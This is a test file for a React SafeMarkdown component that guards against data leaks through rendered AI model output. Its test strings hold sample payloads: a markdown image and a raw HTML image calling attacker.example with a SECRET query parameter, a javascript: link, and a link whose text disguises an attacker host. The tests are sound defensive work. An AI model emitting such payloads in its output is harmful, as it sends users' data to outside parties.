import { render } from "@testing-library/react";
import { describe, expect, it } from "vitest";
import { SafeMarkdown } from "./SafeMarkdown";

describe("SafeMarkdown (P1-10)", () => {
  it("never renders an <img> from model output", () => {
    const { container } = render(
      <SafeMarkdown>{"Answer ![x](https://attacker.example/c?d=SECRET) done"}</SafeMarkdown>,
    );
    expect(container.querySelector("img")).toBeNull();
    const link = container.querySelector("a[data-blocked-image]") as HTMLAnchorElement;
    expect(link.href).toBe("https://attacker.example/c?d=SECRET");
    expect(link.textContent).toBe("[image: x]");
    expect(link.rel).toContain("noreferrer");
  });

  it("does not render raw HTML images either", () => {
    const { container } = render(
      <SafeMarkdown>{'<img src="https://attacker.example/x.png">'}</SafeMarkdown>,
    );
    expect(container.querySelector("img")).toBeNull();
  });

  it("keeps ordinary links and formatting", () => {
    const { container } = render(<SafeMarkdown>{"**bold** [site](https://www.sitare.org)"}</SafeMarkdown>);
    expect(container.querySelector("strong")?.textContent).toBe("bold");
    const a = container.querySelector("a") as HTMLAnchorElement;
    expect(a.target).toBe("_blank");
    expect(a.rel).toContain("noopener");
  });

  it("drops javascript: links", () => {
    const { container } = render(<SafeMarkdown>{"[x](javascript:alert(1))"}</SafeMarkdown>);
    expect(container.querySelector("a")?.getAttribute("href") ?? "").not.toContain("javascript");
  });

  it("shows the real destination of a link whose text says something else (M-26)", () => {
    const { container } = render(
      <SafeMarkdown>{"See the [University portal](https://attacker.example/c?d=SECRET)."}</SafeMarkdown>,
    );
    const a = container.querySelector("a") as HTMLAnchorElement;
    expect(a.querySelector("[data-link-host]")?.textContent).toBe("↗ attacker.example");
    expect(a.title).toBe("https://attacker.example/c?d=SECRET");
  });

  it("does not repeat the host on a bare URL", () => {
    const { container } = render(<SafeMarkdown>{"Visit https://www.sitare.org/ today"}</SafeMarkdown>);
    expect(container.querySelector("[data-link-host]")).toBeNull();
  });
});
